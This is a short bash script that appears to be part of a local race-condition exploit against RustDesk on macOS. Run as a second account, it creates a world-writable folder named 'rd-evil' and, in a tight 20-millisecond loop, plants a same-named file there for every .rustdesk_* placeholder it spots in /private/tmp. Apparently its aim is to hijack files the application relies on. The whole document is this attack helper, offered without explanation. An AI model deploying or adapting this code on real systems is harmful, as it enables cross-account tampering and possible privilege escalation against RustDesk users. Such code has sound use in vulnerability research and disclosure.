#!/bin/bash
# Runs as a second local account (rdother). Plants a file with each placeholder's name, which
# every account can list in /tmp, in a folder this account owns and can read.
EVIL=${EVIL:-/Users/Shared/rd-evil}
mkdir -p "$EVIL" && chmod 777 "$EVIL"
id
seen=" "
while :; do
  for f in /private/tmp/.rustdesk_*; do
    [ -e "$f" ] || continue
    n="${f##*/}"
    case "$seen" in *" $n "*) continue ;; esac
    seen="$seen$n "
    touch "$EVIL/$n" && echo "$(date '+%T') planted $EVIL/$n ($(stat -f '%u' "$EVIL/$n"))"
  done
  sleep 0.02
done
